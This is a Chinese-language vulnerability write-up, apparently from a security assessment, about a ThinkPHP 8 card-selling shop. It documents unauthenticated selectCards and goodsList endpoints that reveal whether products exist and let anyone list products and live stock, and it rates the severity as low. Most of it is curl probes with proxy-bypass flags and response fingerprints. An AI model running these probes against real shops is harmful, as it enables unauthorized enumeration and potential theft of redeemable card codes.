# 秋风发卡系（ThinkPHP 8 发卡商城）POST /shopApi/Shop/selectCards 零鉴权号池动作 + 商品/库存枚举

## 一句话
选号动作 `/shopApi/Shop/selectCards`（及 `selectCardsPre`）零 Cookie/零 token/零 Referer 即进入业务逻辑；真实 goods_key 回 70B「商品未开启选号」、不存在/缺参回 64B「商品不存在」，构成零凭据商品存在性 oracle。该动作按前端契约设计返回某商品可售号池 list，**一旦商品开启选号即可匿名直读号池/兑换凭证条目**，绕过下单与订单查询首读锁。同批 goodsList 亦零鉴权，可枚举全部商品与实时库存。

## 前置条件
1. 目标：秋风发卡系 ThinkPHP 8 发卡商城，`?s=<app>/<ctrl>/<act>` 活路由（app 前缀 /shopApi /merchantApi /adminApi，Vue3 前端）。
2. 零账号 / 零 Cookie / 零 token / 零 Referer。
3. **必须直连**：`curl -sS -k -4 --noproxy '*'`（或 python requests `trust_env=False`）。平台 mitm 代理对该域 TLS 握手失败 → 全阴性假结论。
4. 已知任一 goods_key（先由零鉴权 goodsList 枚举获得）。

## 0) 判活基线（区分真应用与统一 404 兜底）
```bash
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/?s=shopApi/System/config' \
  -H 'Content-Type: application/json' -d '{}'
# → 200 / 约 2640B 真实业务 JSON

curl -sS -k -4 --noproxy '*' 'https://<target>/?s=shopApi/zz<random>/zzact'
# → 404 / 约 2308B「File Not Found」（统一兜底基线）
```

## 1) 主判据：selectCards 零鉴权（零任何认证头）
```bash
# 真实 goods_key → 70B「商品未开启选号」（已进入业务逻辑：商品存在 + 选号开关）
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/?s=shopApi/Shop/selectCards' \
  -H 'Content-Type: application/json' \
  --data '{"goods_key":"<真实goods_key>","current":1,"pageSize":5}'
# → 200 / 70B
# {"code":0,"msg":"商品未开启选号","time":<ts>,"data":null}

# 随机 goods_key（或 body {} 缺参）→ 64B「商品不存在」
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/?s=shopApi/Shop/selectCards' \
  -H 'Content-Type: application/json' \
  --data '{"goods_key":"zzrand79938","current":1,"pageSize":5}'
# → 200 / 64B
# {"code":0,"msg":"商品不存在","time":<ts>,"data":null}
```
判据：**70B vs 64B 稳定二分** ⇒ 零凭据即可判定任意 goods_key 是否存在（以及是否存在且未开启选号）。
实测：多个真实 card 商品（如 1sdgk0 / vvf3o3 / 4oy6sq）3/3 均 200/70B。

## 2) 契约出处（目标自有前端 chunk，非猜测）
`chunks/select-cards.<hash>.js`（约 81516 行）即「选择账号」弹窗：
```js
const Z = await So.post("/shopApi/Shop/selectCards",
  {goods_key: vn.value, current: P.current, pageSize: P.pageSize});
if (Z.code === 1) { const {total:k, list:an} = Z.data; ... }   // 期望 total/list 号池
await So.post("/shopApi/Shop/selectCardsPre", {goods_key: vn.value, ids: dn.value}); // 勾选确认
```
⇒ 服务端该动作按设计返回某 goods_key 的**可售号池 list（total/list）**——「选择账号」弹窗数据源。`selectCardsPre` 同族同样零鉴权（示例 {"goods_key":"1sdgk0","ids":[1,2,3]} → 200/70B 同文案）。

## 3) 同批：goodsList 零鉴权商品与库存枚举
```bash
curl -sS -k -4 --noproxy '*' -X POST 'https://<target>/?s=shopApi/Shop/goodsList' \
  -H 'Content-Type: application/json' \
  --data '{"token":"<店铺token>","goods_type":"card","current":1,"pageSize":40}'
# → 200 / 约 18KB；data.total=15；每项含 goods_key/name/price/description/category/user.token/extend.stock_count
# 实测某店实时库存：w5xrev=29、pf9d3x=41、cajvyr=11、at0rbl=4 等
# 换另一店铺 token → total=4；goods_type=article → total=0
```
用途：为 selectCards 提供 goods_key 输入；同时是实时库存枚举面。

## 危害上限与定级（防夸大）
- 全站 card 商品**当前均未开启选号**：goodsList 的 extend 仅含 {stock_count, show_stock_type, send_order, limit_count, query_password_status}；多个真实商品实测全部 70B ⇒ 未取到任何兑换凭证明文。
- selectCards 在 code=0 时恒返回 data:null，无「降级泄露」；全程只读、无写操作。定 **low**。
- **上修条件**：任一 card 商品开启选号后，同一零鉴权请求即匿名列出该商品待售账号/兑换凭证条目（绕过下单与订单查询首读锁）⇒ 届时按 high 处理。

## 负结论（同批，防误升级）
- `GET /shopApi/Order/exportCards?trade_no=<单号>` 与 Order/info 共用「联系方式」前门（均 91B {"code":0,"msg":"请使用联系方式重新查询后操作"}；追加 contact= / query_password= 不变）→ **不能**绕过首读锁。
- 不存在单号 → 500/6827B ThinkPHP 8.0.3 异常页（订单存在性 oracle 第 4 副本，另有 checkOrderStatus / Order/info / complaintInfo 三条）。
- 隐藏动作扫描：Order 控制器 13 个 + Shop 控制器 10 个交付语义候选动作全部 404/2308B 统一兜底（md5 6746386d）→ 动作白名单精确注册，无前端未登记的交付读取动作。

## 判据速记 / 失败时常见原因
| 观察 | 含义 |
|---|---|
| 真实 goods_key → 200/70B「商品未开启选号」 | 零鉴权进入业务逻辑；商品存在 oracle 成立 |
| 随机/缺参 → 200/64B「商品不存在」 | 二分另一半，字节长稳定 |
| 200/70B 且 data 非 null | 商品已开启选号 → 可能直读号池，危害上修 high，停手上报 |
| 回到 code:0 前需 Cookie/token | 零鉴权不成立（本副本实测不需要） |
| 全部 404/2308B「File Not Found」 | 路由写错（必须 `?s=shopApi/Shop/<act>`）或请求被代理改写 |
| curl 000 / TLS 握手失败 | 走了 mitm 代理；加 `--noproxy '*' -4 -k` |

## 证伪条件
① 若 selectCards 需 Cookie/token 才回 code:0 → 零鉴权不成立；② 若真实 goods_key 与随机 goods_key 返回同构 → 存在性 oracle 不成立；③ 若对未开启选号商品仍返回 data.list → 可直读号池、上修 high；④ 若前端 chunk 中该调用点不存在 → 契约属猜测。实测四点均未触发。